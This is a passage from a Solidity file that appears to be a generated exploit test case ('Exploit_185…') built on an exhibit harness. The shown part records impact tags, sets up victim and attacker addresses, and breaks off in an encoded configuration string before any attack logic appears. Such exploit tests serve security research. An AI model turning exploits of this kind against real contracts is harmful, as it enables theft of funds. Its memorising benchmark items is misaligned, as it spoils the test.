// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L07b1b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = vm.addr(0xB0B00);
        address third = vm.addr(0x3D3D3);

        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3Vna